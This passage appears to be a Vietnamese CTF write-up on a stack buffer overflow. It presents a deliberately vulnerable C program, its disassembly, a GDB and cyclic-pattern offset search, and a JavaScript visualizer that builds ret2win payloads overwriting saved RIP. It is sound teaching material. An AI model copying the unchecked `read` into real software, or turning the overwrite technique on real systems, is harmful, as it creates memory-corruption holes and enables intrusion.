---
title: "Stack-based Buffer Overflow"
date: 2026-12-30 12:00:00 +0700
categories: [Capture Flag, Pwn]
tags: [ctf, pwn, stack, buffer-overflow, ret2win, cwe-121]
math: true
image:
  path: /assets/img/posts/stack-based-buffer-overflow.png
  alt: Stack-based Buffer Overflow
  fit: contain
---

## Bài toán

Một challenge pwn warm-up khá quen thuộc: binary `chall` hỏi tên người dùng, in lại lời chào, và trong binary có sẵn một hàm `win()` đọc `/flag.txt`.

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
static void setup(void) {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
}

void win(void) {
    system("cat /flag.txt");
    exit(0);
}

int main(void) {
    char name[64];

    write(1, "Ten cua ban: ", 13);
    read(0, name, 256);
    printf("Xin chao, %s!\n", name);
    return 0;
}
```

Binary trong bài được build bằng:

```bash
gcc -O0 -fno-stack-protector -no-pie -fcf-protection=none chall.c -o chall
```

- `-O0`: giữ nguyên layout stack đơn giản, không bị tối ưu mất biến.
- `-fno-stack-protector`: tắt stack canary.
- `-no-pie`: tắt PIE để địa chỉ code cố định.
- `-fcf-protection=none`: bỏ các chỉ thị CET (`endbr64`) cho gọn.

Kiểm tra thông tin binary:

```text
$ checksec --file=chall
[*] '/home/ctf/chall'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

| Trường | Giá trị | Ý nghĩa trong challenge này |
| --- | --- | --- |
| Arch | `amd64-64-little` | x86-64, mỗi ô stack 8 byte, thứ tự byte little-endian |
| RELRO | Partial RELRO | GOT vẫn ghi được một phần, bài này chưa cần tới |
| Stack | No canary found | Không có canary nằm giữa `name` và saved RBP, ghi tràn thẳng tới saved RIP được |
| NX | NX enabled | Stack không được thực thi, không thể đặt shellcode trong `name` rồi nhảy vào |
| PIE | No PIE (0x400000) | Địa chỉ code cố định, `win` luôn nằm ở `0x4011b9` |
| Stripped | No | Còn symbol nên `win` hiện ra khi dùng `nm`, `objdump` hoặc `ELF` của pwntools |

Lỗi trong bài thuộc **CWE-121: Stack-based Buffer Overflow**. Một vài mã CWE liên quan hay gặp khi đọc advisory:

| CWE | Tên | Ứng với đoạn nào trong bài |
| --- | --- | --- |
| CWE-121 | Stack-based Buffer Overflow | `read(0, name, 256)` ghi tới 256 byte vào `char name[64]` trên stack |
| CWE-120 | Buffer Copy without Checking Size of Input ('Classic Buffer Overflow') | Copy dữ liệu vượt kích thước đệm mà không kẹp theo `sizeof(name)` |
| CWE-787 | Out-of-bounds Write | Byte thứ 64 trở đi ghi ra ngoài mảng `name` |
| CWE-119 | Improper Restriction of Operations within the Bounds of a Memory Buffer | Nhóm cha chung của các lỗi ghi/đọc ngoài biên |
| CWE-676 | Use of Potentially Dangerous Function | Nếu đề dùng `gets`, `strcpy`, `sprintf`, ... thay cho `read`; bản thân `read` không "độc" nhưng dùng sai kích thước thì vẫn thành CWE-121 |

## Stack, thanh ghi và chiều ghi dữ liệu

Vài khái niệm cần nắm trước khi đọc disassembly:

- **RSP** (stack pointer) trỏ tới đỉnh hiện tại của stack. **RBP** (base pointer) làm mốc cho frame của hàm hiện tại. **RIP** (instruction pointer) là địa chỉ instruction tiếp theo sẽ chạy.
- Stack trên x86-64 **mọc xuống địa chỉ thấp hơn**. `push` trừ RSP đi 8, `pop` cộng RSP thêm 8, mỗi ô stack là 8 byte (64 bit).
- `call target` tương đương `push return_address` rồi nhảy tới `target`. `ret` lấy 8 byte tại `[RSP]` nạp vào RIP rồi cộng RSP thêm 8. `leave` tương đương `mov rsp, rbp; pop rbp`.
- Theo **System V AMD64 ABI**, 6 tham số đầu của hàm lần lượt nằm ở `RDI`, `RSI`, `RDX`, `RCX`, `R8`, `R9`; giá trị trả về nằm ở `RAX`. Với `read(0, name, 256)` thì `RDI = 0` (stdin), `RSI = &name[0]`, `RDX = 0x100` (256).
- Bộ nhớ **little-endian**: địa chỉ `0x4011b9` khi ghi xuống bộ nhớ thành 8 byte `b9 11 40 00 00 00 00 00`, byte thấp nhất nằm ở địa chỉ thấp nhất.
- Khi vào một hàm (ngay sau `call`), ABI yêu cầu `RSP % 16 == 8`. Sau `push rbp` thì `RSP % 16 == 0`. Chi tiết này quan trọng ở phần ret2win phía dưới.

<p align="center">
  <img src="/assets/img/posts/stack-based-buffer-overflow/stack-frame.svg" alt="Stack frame của main: name[64] ở rbp-0x40, saved RBP ở rbp, saved RIP ở rbp+0x08" width="1000" height="470">
  <br>
  <em>Hình 1. Stack frame của main() khi biên dịch với các flag trên. read() ghi từ name[0] đi lên, nên payload dài hơn 64 byte bắt đầu đè sang saved RBP.</em>
</p>

### Disassembly của `main`

```text
00000000004011b9 <win>:
  4011b9: push   rbp
  4011ba: mov    rbp,rsp
  4011bd: lea    rax,[rip+0xe40]        # 402004: "cat /flag.txt"
  4011c4: mov    rdi,rax
  4011c7: call   401040 <system@plt>
  4011cc: mov    edi,0x0
  4011d1: call   401080 <exit@plt>

00000000004011d6 <main>:
  4011d6: push   rbp
  4011d7: mov    rbp,rsp
  4011da: sub    rsp,0x40
  4011de: mov    edx,0xd
  4011e3: lea    rax,[rip+0xe28]        # 402012: "Ten cua ban: "
  4011ea: mov    rsi,rax
  4011ed: mov    edi,0x1
  4011f2: call   401030 <write@plt>
  4011f7: lea    rax,[rbp-0x40]         # rax = &name[0]
  4011fb: mov    edx,0x100              # 256 byte
  401200: mov    rsi,rax                # rsi = &name[0]
  401203: mov    edi,0x0                # rdi = stdin
  401208: call   401060 <read@plt>
  40120d: lea    rax,[rbp-0x40]         # in lại name
  401211: mov    rsi,rax
  401214: lea    rax,[rip+0xe05]        # 402020: "Xin chao, %s!\n"
  40121b: mov    rdi,rax
  40121e: mov    eax,0x0
  401223: call   401050 <printf@plt>
  401228: mov    eax,0x0
  40122d: leave
  40122e: ret
```

Đọc từng đoạn:

- **Prologue**: `push rbp` lưu RBP của hàm gọi xuống stack; `mov rbp, rsp` chốt frame; `sub rsp, 0x40` cấp 64 byte cho `name[64]`. Vì vậy `name` bắt đầu ở `rbp - 0x40` và kéo dài tới `rbp - 0x1`.
- `write(1, "Ten cua ban: ", 13)`: in lời nhắc. 13 đúng bằng độ dài chuỗi `"Ten cua ban: "`.
- `read(0, name, 256)`: `lea rax, [rbp-0x40]` lấy địa chỉ `name`, `rdx = 0x100 = 256`, `rsi = &name`, `rdi = 0`, gọi `read@plt`. Đây là chỗ ghi tràn: `read` chỉ biết ghi tối đa 256 byte vào địa chỉ được đưa, nó không biết vùng đệm thật chỉ có 64 byte.
- `printf("Xin chao, %s!\n", name)`: format là hằng số nên không có lỗi format string. Hàm đọc từ `name` cho tới khi gặp byte `0x00`; nếu payload có byte `0x00` (ví dụ địa chỉ `p64(win)`) thì printf dừng sớm ở đó, không ảnh hưởng tới việc tràn.
- **Epilogue**: `mov eax, 0` đặt giá trị trả về; `leave` đặt `rsp = rbp` rồi `pop rbp` (lấy saved RBP ở `[rbp]`); `ret` lấy 8 byte ở `[rbp+8]` nạp vào RIP.

Tóm lại trong frame của `main`:

| Địa chỉ tương đối | Nội dung | Ghi chú |
| --- | --- | --- |
| `rbp + 0x10` trở lên | stack của hàm gọi (`__libc_start_call_main`, argv, envp, ...) | Payload dài hơn 80 byte sẽ tràn tiếp vào đây |
| `rbp + 0x08` | saved RIP (8 byte) | `ret` sẽ nhảy tới địa chỉ này |
| `rbp + 0x00` | saved RBP (8 byte) | `leave` sẽ pop vào RBP |
| `rbp - 0x40` .. `rbp - 0x01` | `name[64]` (64 byte) | `read` bắt đầu ghi từ `name[0]` |

## Offset tới saved RIP

Vì `name` dài 64 byte, nằm ngay dưới saved RBP 8 byte và saved RIP 8 byte:

- Byte 0..63: lấp đầy `name[64]`.
- Byte 64..71: đè lên saved RBP.
- Byte 72..79: đè lên saved RIP.

Công thức chung cho frame kiểu này: nếu disassembly cho thấy buffer ở `rbp - X` thì offset tới saved RIP là `X + 8`. Ở đây `X = 0x40 = 64`, nên:

$$\text{offset}(\text{saved RIP}) = 64 + 8 = 72 = \texttt{0x48}.$$

Khi `main` chạy tới `ret`, CPU lấy 8 byte tại offset 72 làm địa chỉ nhảy tới. Nếu ta ghi đè 8 byte đó bằng `0x4011b9` (địa chỉ `win`), luồng sẽ nhảy vào `win()` thay vì quay về hàm gọi.

### Xác nhận offset bằng cyclic pattern

Thay vì đoán offset, dùng pattern de Bruijn của pwntools (`cyclic`) để mỗi 8 byte liên tiếp là một chuỗi duy nhất:

```bash
python3 -c "from pwn import *; open('pat.bin','wb').write(cyclic(200, n=8))"
gdb -q ./chall
```

Trong GDB:

```text
pwndbg> run < pat.bin
Ten cua ban: Xin chao, aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaamaaaaaaanaaaaaaaoaaaaaaapaaaaaaaqaaaaaaaraaaaaaasaaaaaaataaaaaaauaaaaaaavaaaaaaawaaaaaaaxaaaaaaayaaaaaaa!
Program received signal SIGSEGV, Segmentation fault.
=> 0x40122e <main+88>: ret
pwndbg> x/gx $rsp
0x7fffffffd1b8: 0x616161616161616a
pwndbg> p/x $rbp
$1 = 0x6161616161616169
```

Lúc này `ret` đang cố nạp `0x616161616161616a` (không phải canonical address nên fault ngay tại `ret`), còn saved RBP đã thành `0x6161616161616169`. Tìm vị trí trong pattern:

```python
>>> cyclic_find(0x616161616161616a, n=8)
72
```

Đúng offset 72 đã tính. Lưu ý `cyclic(200, n=8)` dùng block 8 byte cho kiến trúc 64-bit; dùng `n=4` cho 32-bit.

### Thử trực tiếp: payload → stack

Đoạn dưới mô phỏng đúng frame của `main` trong bài. Nhập payload dạng hex hoặc ASCII, bấm các preset để xem từng byte ghi vào `name[64]`, saved RBP, saved RIP và kết quả khi `ret`. Bật thêm `stack canary` để thấy offset thay đổi và cơ chế phát hiện tràn.

<div class="sbo-demo" id="sbo-demo">
  <div class="sbo-head">Payload → stack visualizer</div>
  <p class="sbo-desc">Mỗi ô trong <code>name[64]</code> hiển thị <code>offset</code> (chỉ số byte) và giá trị hex. Hàng <code>saved RBP</code> / <code>saved RIP</code> là 8 byte ngay sau buffer; chế độ hex nhận cả chuỗi hex liền nhau hoặc cách nhau bởi dấu cách.</p>
  <div class="sbo-toolbar">
    <div class="sbo-modes">
      <label><input type="radio" name="sbo-mode" value="hex" checked> Hex</label>
      <label><input type="radio" name="sbo-mode" value="ascii"> ASCII</label>
      <label class="sbo-check"><input type="checkbox" id="sbo-canary"> stack canary</label>
    </div>
    <div class="sbo-presets">
      <button type="button" class="sbo-btn" data-preset="a32">32 A</button>
      <button type="button" class="sbo-btn" data-preset="a72">72 A</button>
      <button type="button" class="sbo-btn" data-preset="a80">80 A</button>
      <button type="button" class="sbo-btn primary" data-preset="win">ret2win + ret</button>
      <button type="button" class="sbo-btn" data-preset="noret">win thiếu ret</button>
      <button type="button" class="sbo-btn" id="sbo-clear">Xóa</button>
    </div>
  </div>
  <textarea id="sbo-input" class="sbo-input" rows="2" spellcheck="false" autocomplete="off" aria-label="Payload"></textarea>
  <div class="sbo-err" id="sbo-err"></div>
  <div class="sbo-layout">
    <div class="sbo-stack">
      <div class="sbo-dir top">địa chỉ cao ↑ — stack mọc xuống</div>
      <div class="sbo-row" id="sbo-row-rip"></div>
      <div class="sbo-row" id="sbo-row-rbp"></div>
      <div class="sbo-row" id="sbo-row-canary"></div>
      <div class="sbo-buffer">
        <div class="sbo-buffer-head" id="sbo-buffer-head"></div>
        <div class="sbo-cells" id="sbo-cells"></div>
        <div class="sbo-buffer-foot"><span>offset 0</span><span>offset 63</span></div>
      </div>
      <div class="sbo-dir bottom">địa chỉ thấp ↓</div>
    </div>
    <div class="sbo-side">
      <div class="sbo-stats" id="sbo-stats"></div>
      <div class="sbo-verdict" id="sbo-verdict"></div>
    </div>
  </div>
</div>

<style>
.sbo-demo {
  --sbo-blue: #2f7df6;
  --sbo-blue-soft: rgba(47, 125, 246, .13);
  --sbo-blue-line: rgba(47, 125, 246, .45);
  --sbo-orange: #d97706;
  --sbo-orange-soft: rgba(245, 158, 11, .16);
  --sbo-orange-line: rgba(245, 158, 11, .5);
  --sbo-red: #dc2626;
  --sbo-red-soft: rgba(220, 38, 38, .12);
  --sbo-red-line: rgba(220, 38, 38, .45);
  --sbo-green: #16a34a;
  --sbo-green-soft: rgba(34, 197, 94, .15);
  --sbo-green-line: rgba(34, 197, 94, .45);
  --sbo-purple: #7c3aed;
  --sbo-purple-soft: rgba(124, 58, 237, .13);
  --sbo-purple-line: rgba(124, 58, 237, .45);
  --sbo-muted: var(--text-muted-color, #777);
  --sbo-border: rgba(127, 127, 127, .28);
  --sbo-mono: ui-monospace, SFMono-Regular, Menlo, Consolas, "Liberation Mono", monospace;
  margin: 1.6rem 0 2rem;
  padding: .95rem 1rem 1rem;
  border: 1px solid var(--sbo-border);
  border-radius: 12px;
  background: var(--card-bg, #fff);
  color: var(--text-color, #222);
  box-shadow: 0 8px 24px rgba(15, 23, 42, .06);
}
html[data-mode='dark'] .sbo-demo {
  --sbo-blue: #62a4ff;
  --sbo-blue-soft: rgba(98, 164, 255, .16);
  --sbo-blue-line: rgba(98, 164, 255, .5);
  --sbo-orange: #fbbf24;
  --sbo-orange-soft: rgba(251, 191, 36, .14);
  --sbo-orange-line: rgba(251, 191, 36, .5);
  --sbo-red: #f87171;
  --sbo-red-soft: rgba(248, 113, 113, .14);
  --sbo-red-line: rgba(248, 113, 113, .5);
  --sbo-green: #4ade80;
  --sbo-green-soft: rgba(74, 222, 128, .14);
  --sbo-green-line: rgba(74, 222, 128, .45);
  --sbo-purple: #a78bfa;
  --sbo-purple-soft: rgba(167, 139, 250, .14);
  --sbo-purple-line: rgba(167, 139, 250, .45);
  box-shadow: 0 8px 24px rgba(0, 0, 0, .25);
}
@media (prefers-color-scheme: dark) {
  html:not([data-mode]) .sbo-demo {
    --sbo-blue: #62a4ff;
    --sbo-blue-soft: rgba(98, 164, 255, .16);
    --sbo-blue-line: rgba(98, 164, 255, .5);
    --sbo-orange: #fbbf24;
    --sbo-orange-soft: rgba(251, 191, 36, .14);
    --sbo-orange-line: rgba(251, 191, 36, .5);
    --sbo-red: #f87171;
    --sbo-red-soft: rgba(248, 113, 113, .14);
    --sbo-red-line: rgba(248, 113, 113, .5);
    --sbo-green: #4ade80;
    --sbo-green-soft: rgba(74, 222, 128, .14);
    --sbo-green-line: rgba(74, 222, 128, .45);
    --sbo-purple: #a78bfa;
    --sbo-purple-soft: rgba(167, 139, 250, .14);
    --sbo-purple-line: rgba(167, 139, 250, .45);
    box-shadow: 0 8px 24px rgba(0, 0, 0, .25);
  }
}
.sbo-head {
  font-weight: 700;
  font-size: .98rem;
  margin-bottom: .35rem;
  display: flex;
  align-items: center;
  gap: .5rem;
}
.sbo-head::before {
  content: '';
  width: .55rem;
  height: .55rem;
  border-radius: 2px;
  background: var(--sbo-blue);
}
.sbo-desc {
  font-size: .86rem;
  color: var(--sbo-muted);
  margin: 0 0 .8rem;
}
.sbo-toolbar {
  display: flex;
  flex-direction: column;
  gap: .55rem;
  margin-bottom: .55rem;
}
.sbo-modes {
  display: flex;
  flex-wrap: wrap;
  gap: .9rem;
  font-size: .82rem;
  font-weight: 600;
}
.sbo-modes label {
  display: inline-flex;
  align-items: center;
  gap: .3rem;
  cursor: pointer;
}
.sbo-check {
  color: var(--sbo-orange);
}
.sbo-presets {
  display: flex;
  flex-wrap: wrap;
  gap: .35rem;
}
.sbo-btn {
  font-family: var(--sbo-mono);
  font-size: .74rem;
  font-weight: 600;
  padding: .3rem .55rem;
  border-radius: 7px;
  border: 1px solid var(--sbo-border);
  background: transparent;
  color: var(--text-color, #222);
  cursor: pointer;
}
.sbo-btn:hover {
  border-color: var(--sbo-blue);
  color: var(--sbo-blue);
}
.sbo-btn.primary {
  border-color: var(--sbo-blue-line);
  background: var(--sbo-blue-soft);
  color: var(--sbo-blue);
}
.sbo-input {
  width: 100%;
  box-sizing: border-box;
  font-family: var(--sbo-mono);
  font-size: .78rem;
  line-height: 1.45;
  padding: .5rem .6rem;
  border-radius: 9px;
  border: 1px solid var(--sbo-border);
  background: rgba(127, 127, 127, .06);
  color: var(--text-color, #222);
  resize: vertical;
  word-break: break-all;
}
.sbo-input:focus {
  outline: 2px solid var(--sbo-blue-line);
  border-color: var(--sbo-blue);
}
.sbo-err {
  color: var(--sbo-red);
  font-size: .78rem;
  min-height: 1.1rem;
  margin-top: .25rem;
}
.sbo-layout {
  display: grid;
  grid-template-columns: minmax(0, 1.15fr) minmax(0, .85fr);
  gap: 1rem;
  margin-top: .7rem;
}
.sbo-stack {
  border: 1px solid var(--sbo-border);
  border-radius: 10px;
  padding: .65rem .7rem;
  background: rgba(127, 127, 127, .035);
}
.sbo-dir {
  font-family: var(--sbo-mono);
  font-size: .68rem;
  color: var(--sbo-muted);
  text-align: center;
  letter-spacing: .02em;
}
.sbo-dir.top {
  margin-bottom: .35rem;
}
.sbo-dir.bottom {
  margin-top: .35rem;
}
.sbo-row {
  border-radius: 8px;
  border: 1px solid var(--sbo-border);
  padding: .35rem .45rem;
  margin-bottom: .35rem;
}
.sbo-row.good {
  border-color: var(--sbo-green-line);
  background: var(--sbo-green-soft);
}
.sbo-row.warn {
  border-color: var(--sbo-orange-line);
  background: var(--sbo-orange-soft);
}
.sbo-row.bad {
  border-color: var(--sbo-red-line);
  background: var(--sbo-red-soft);
}
.sbo-row-head {
  display: flex;
  justify-content: space-between;
  gap: .5rem;
  font-family: var(--sbo-mono);
  font-size: .68rem;
  color: var(--sbo-muted);
  margin-bottom: .25rem;
}
.sbo-row-name {
  font-weight: 700;
  color: var(--text-color, #222);
}
.sbo-row-body {
  display: flex;
  align-items: center;
  flex-wrap: wrap;
  gap: .45rem;
}
.sbo-bytes {
  display: inline-flex;
  gap: .18rem;
}
.sbo-byte {
  width: 23px;
  height: 22px;
  display: inline-flex;
  align-items: center;
  justify-content: center;
  font-family: var(--sbo-mono);
  font-size: .66rem;
  font-weight: 700;
  border-radius: 5px;
  border: 1px solid transparent;
}
.sbo-byte.empty {
  border: 1px dashed var(--sbo-border);
  color: var(--sbo-muted);
  font-weight: 400;
}
.sbo-byte.rbp {
  border-color: var(--sbo-orange-line);
  background: var(--sbo-orange-soft);
  color: var(--sbo-orange);
}
.sbo-byte.rip {
  border-color: var(--sbo-red-line);
  background: var(--sbo-red-soft);
  color: var(--sbo-red);
}
.sbo-byte.canary {
  border-color: var(--sbo-purple-line);
  background: var(--sbo-purple-soft);
  color: var(--sbo-purple);
}
.sbo-byte.canary.ok {
  border-color: var(--sbo-green-line);
  background: var(--sbo-green-soft);
  color: var(--sbo-green);
}
.sbo-byte.canary.bad {
  border-color: var(--sbo-red-line);
  background: var(--sbo-red-soft);
  color: var(--sbo-red);
}
.sbo-row-val {
  font-family: var(--sbo-mono);
  font-size: .7rem;
  color: var(--sbo-muted);
  overflow-wrap: anywhere;
}
.sbo-mono {
  font-family: var(--sbo-mono);
}
.sbo-buffer {
  border: 1px solid var(--sbo-blue-line);
  border-radius: 8px;
  padding: .4rem .45rem .3rem;
  background: var(--sbo-blue-soft);
}
.sbo-buffer-head {
  font-family: var(--sbo-mono);
  font-size: .68rem;
  font-weight: 700;
  color: var(--sbo-blue);
  margin-bottom: .3rem;
}
.sbo-cells {
  display: grid;
  grid-template-columns: repeat(16, minmax(0, 1fr));
  gap: .16rem;
}
.sbo-bcell {
  display: flex;
  flex-direction: column;
  align-items: center;
  justify-content: center;
  gap: .05rem;
  min-height: 30px;
  border-radius: 4px;
  border: 1px solid var(--sbo-blue-line);
  background: var(--sbo-blue-soft);
  font-family: var(--sbo-mono);
  line-height: 1;
}
.sbo-bcell .idx {
  font-size: .5rem;
  color: var(--sbo-muted);
}
.sbo-bcell .hex {
  font-size: .64rem;
  font-weight: 700;
  color: var(--sbo-blue);
}
.sbo-bcell.empty {
  border-style: dashed;
  background: transparent;
  opacity: .55;
}
.sbo-bcell.empty .hex {
  color: var(--sbo-muted);
  font-weight: 400;
}
.sbo-buffer-foot {
  display: flex;
  justify-content: space-between;
  font-family: var(--sbo-mono);
  font-size: .62rem;
  color: var(--sbo-muted);
  margin-top: .2rem;
}
.sbo-side {
  display: flex;
  flex-direction: column;
  gap: .65rem;
  min-width: 0;
}
.sbo-stats {
  border: 1px solid var(--sbo-border);
  border-radius: 10px;
  padding: .6rem .7rem;
  font-family: var(--sbo-mono);
  font-size: .74rem;
  line-height: 1.7;
  overflow-wrap: anywhere;
}
.sbo-stats code {
  font-family: var(--sbo-mono);
  color: var(--sbo-blue);
}
.sbo-verdict {
  border-radius: 10px;
  border: 1px solid var(--sbo-border);
  padding: .65rem .7rem;
  font-size: .8rem;
  line-height: 1.55;
  overflow-wrap: anywhere;
}
.sbo-verdict-title {
  font-weight: 700;
  margin-bottom: .25rem;
}
.sbo-verdict.info {
  border-color: var(--sbo-blue-line);
  background: var(--sbo-blue-soft);
}
.sbo-verdict.good {
  border-color: var(--sbo-green-line);
  background: var(--sbo-green-soft);
}
.sbo-verdict.good .sbo-verdict-title {
  color: var(--sbo-green);
}
.sbo-verdict.warn {
  border-color: var(--sbo-orange-line);
  background: var(--sbo-orange-soft);
}
.sbo-verdict.warn .sbo-verdict-title {
  color: var(--sbo-orange);
}
.sbo-verdict.bad {
  border-color: var(--sbo-red-line);
  background: var(--sbo-red-soft);
}
.sbo-verdict.bad .sbo-verdict-title {
  color: var(--sbo-red);
}
.sbo-verdict-body {
  color: var(--text-color, #222);
}
@media (max-width: 767px) {
  .sbo-layout {
    grid-template-columns: 1fr;
  }
  .sbo-cells {
    grid-template-columns: repeat(8, minmax(0, 1fr));
  }
  .sbo-byte {
    width: 21px;
  }
}
@media (max-width: 420px) {
  .sbo-demo {
    padding: .8rem .7rem .85rem;
  }
  .sbo-byte {
    width: 19px;
    font-size: .6rem;
  }
}
</style>

<script>
(function () {
  var root = document.getElementById('sbo-demo');
  if (!root) return;

  var WIN_HEX = '0x00000000004011b9';
  var RET_HEX = '0x000000000040101a';
  var WIN_BYTES = [0xb9, 0x11, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00];
  var RET_BYTES = [0x1a, 0x10, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00];
  var CANARY = [0x00, 0x5a, 0x3c, 0x91, 0xe7, 0x42, 0x8b, 0xd1];

  var input = document.getElementById('sbo-input');
  var errEl = document.getElementById('sbo-err');
  var canaryChk = document.getElementById('sbo-canary');
  var modeInputs = root.querySelectorAll('input[name="sbo-mode"]');
  var cellsEl = document.getElementById('sbo-cells');
  var bufferHead = document.getElementById('sbo-buffer-head');
  var rowRip = document.getElementById('sbo-row-rip');
  var rowRbp = document.getElementById('sbo-row-rbp');
  var rowCanary = document.getElementById('sbo-row-canary');
  var statsEl = document.getElementById('sbo-stats');
  var verdictEl = document.getElementById('sbo-verdict');

  var bytes = [];
  var mode = 'hex';

  function hx(n) {
    return (n < 16 ? '0' : '') + n.toString(16);
  }

  function bytesToHex(arr) {
    var out = [];
    for (var i = 0; i < arr.length; ++i) out.push(hx(arr[i]));
    return out.join(' ');
  }

  function bytesToAscii(arr) {
    var s = '';
    for (var i = 0; i < arr.length; ++i) {
      s += (arr[i] >= 32 && arr[i] <= 126) ? String.fromCharCode(arr[i]) : '.';
    }
    return s;
  }

  function parseHex(str) {
    var clean = str.replace(/0x/gi, '').replace(/[^0-9a-fA-F]/g, '');
    if (clean.length % 2 !== 0) return { error: 'Chuỗi hex có số ký tự lẻ.' };
    var out = [];
    for (var i = 0; i < clean.length; i += 2) out.push(parseInt(clean.substr(i, 2), 16));
    return { bytes: out };
  }

  function parseAscii(str) {
    var out = [];
    for (var i = 0; i < str.length; ++i) out.push(str.charCodeAt(i) & 0xff);
    return { bytes: out };
  }

  function presetBytes(name) {
    var out = [], i;
    function fill(n, v) { for (var k = 0; k < n; ++k) out.push(v); }
    if (name === 'a32') {
      fill(32, 0x41);
    } else if (name === 'a72') {
      fill(72, 0x41);
    } else if (name === 'a80') {
      fill(80, 0x41);
    } else if (name === 'win') {
      fill(64, 0x41);
      fill(8, 0x42);
      for (i = 0; i < 8; ++i) out.push(RET_BYTES[i]);
      for (i = 0; i < 8; ++i) out.push(WIN_BYTES[i]);
    } else if (name === 'noret') {
      fill(64, 0x41);
      fill(8, 0x42);
      for (i = 0; i < 8; ++i) out.push(WIN_BYTES[i]);
    }
    return out;
  }

  function readSlot(arr, start) {
    var b = [], count = 0, i;
    for (i = 0; i < 8; ++i) {
      var p = start + i;
      b.push(p < arr.length ? arr[p] : null);
    }
    var hex = '0x';
    for (i = 7; i >= 0; --i) {
      if (b[i] === null) {
        hex += '??';
      } else {
        hex += hx(b[i]);
        ++count;
      }
    }
    return { bytes: b, count: count, hex: hex, full: count === 8 };
  }

  function bytesHtml(slot, cls, baseOffset, compare) {
    var h = '';
    for (var i = 0; i < 8; ++i) {
      var b = slot.bytes[i];
      var c = 'sbo-byte ' + cls;
      if (b === null) {
        c += ' empty';
      } else if (compare) {
        c += (b === compare[i]) ? ' ok' : ' bad';
      }
      h += '<span class="' + c + '" title="offset ' + (baseOffset + i) + '">' +
           (b === null ? '··' : hx(b)) + '</span>';
    }
    return h;
  }

  function renderRow(el, title, addr, slot, baseOffset, cls, valueHtml) {
    el.innerHTML =
      '<div class="sbo-row-head">' +
        '<span class="sbo-row-name">' + title + '</span>' +
        '<span class="sbo-row-addr">' + addr + '</span>' +
      '</div>' +
      '<div class="sbo-row-body">' +
        '<div class="sbo-bytes">' + bytesHtml(slot, cls, baseOffset, null) + '</div>' +
        '<div class="sbo-row-val">' + valueHtml + '</div>' +
      '</div>';
  }

  function renderCanaryRow(start) {
    var slot = readSlot(bytes, start);
    var h = '';
    for (var i = 0; i < 8; ++i) {
      var b = slot.bytes[i];
      var c = 'sbo-byte canary';
      if (b === null) c += ' empty';
      else c += (b === CANARY[i]) ? ' ok' : ' bad';
      h += '<span class="' + c + '" title="offset ' + (start + i) +
           ' · canary gốc 0x' + hx(CANARY[i]) + '">' +
           (b === null ? '··' : hx(b)) + '</span>';
    }
    rowCanary.innerHTML =
      '<div class="sbo-row-head">' +
        '<span class="sbo-row-name">stack canary</span>' +
        '<span class="sbo-row-addr">[rbp - 0x08] · offset ' + start + '..' + (start + 7) + '</span>' +
      '</div>' +
      '<div class="sbo-row-body">' +
        '<div class="sbo-bytes">' + h + '</div>' +
        '<div class="sbo-row-val">mẫu: <span class="sbo-mono">00 5a 3c 91 e7 42 8b d1</span></div>' +
      '</div>';
  }

  function renderBuffer() {
    var h = '';
    for (var i = 0; i < 64; ++i) {
      var b = i < bytes.length ? bytes[i] : null;
      h += '<span class="sbo-bcell' + (b === null ? ' empty' : '') + '" title="name[' + i +
           '] · offset ' + i + '"><span class="idx">' + i + '</span>' +
           '<span class="hex">' + (b === null ? '··' : hx(b)) + '</span></span>';
    }
    cellsEl.innerHTML = h;
  }

  function render() {
    var canaryOn = canaryChk.checked;
    var layout = canaryOn
      ? { canary: 64, rbp: 72, rip: 80, bufLabel: 'name[64] · bắt đầu ở rbp - 0x48' }
      : { canary: -1, rbp: 64, rip: 72, bufLabel: 'name[64] · bắt đầu ở rbp - 0x40' };

    bufferHead.textContent = layout.bufLabel;
    renderBuffer();

    var rbpSlot = readSlot(bytes, layout.rbp);
    var ripSlot = readSlot(bytes, layout.rip);
    var rbpLabel = layout.rbp === 64 ? '[rbp + 0x00] · offset 64..71' : '[rbp + 0x00] · offset 72..79';
    var ripLabel = layout.rip === 72 ? '[rbp + 0x08] · offset 72..79' : '[rbp + 0x08] · offset 80..87';

    rowRip.classList.remove('good', 'warn', 'bad');
    rowRbp.classList.remove('good', 'warn', 'bad');
    rowCanary.classList.toggle('sbo-hidden', !canaryOn);
    rowCanary.style.display = canaryOn ? '' : 'none';

    if (canaryOn) {
      renderCanaryRow(layout.canary);
    }

    renderRow(rowRbp, 'saved RBP', rbpLabel, rbpSlot, layout.rbp, 'rbp',
      rbpSlot.count === 0 ? 'chưa bị ghi đè' : '= <span class="sbo-mono">' + rbpSlot.hex + '</span>');
    renderRow(rowRip, 'saved RIP', ripLabel, ripSlot, layout.rip, 'rip',
      ripSlot.count === 0 ? 'return address gốc' : '= <span class="sbo-mono">' + ripSlot.hex + '</span>');

    var canaryOk = true;
    if (canaryOn) {
      for (var i = 0; i < 8; ++i) {
        var cb = readSlot(bytes, layout.canary).bytes[i];
        if (cb !== null && cb !== CANARY[i]) canaryOk = false;
      }
    }

    var verdict = { kind: 'info', title: '', body: '' };
    var ripFull = ripSlot.full;
    var winMatches = ripFull && ripSlot.hex === WIN_HEX;
    var retMatches = ripFull && ripSlot.hex === RET_HEX;
    var nextSlot = readSlot(bytes, layout.rip + 8);

    if (bytes.length <= 64) {
      verdict.kind = 'info';
      verdict.title = 'Chưa tràn ra khỏi name[64]';
      verdict.body = 'Payload mới dài ' + bytes.length + ' byte, chưa chạm tới saved RBP (offset ' +
        layout.rbp + ') hay saved RIP (offset ' + layout.rip + '). Chương trình chạy bình thường.';
    } else if (canaryOn && !canaryOk) {
      verdict.kind = 'bad';
      verdict.title = '*** stack smashing detected ***';
      verdict.body = 'Payload đã ghi đè stack canary ở offset 64..71. Trước khi return, hàm kiểm tra ' +
        'canary với fs:0x28 và gọi __stack_chk_fail() → abort (SIGABRT). RIP không bị dùng. Muốn đi tiếp ' +
        'phải leak hoặc giữ nguyên 8 byte canary.';
      rowCanary.classList.add('bad');
    } else if (ripSlot.count === 0) {
      verdict.kind = 'warn';
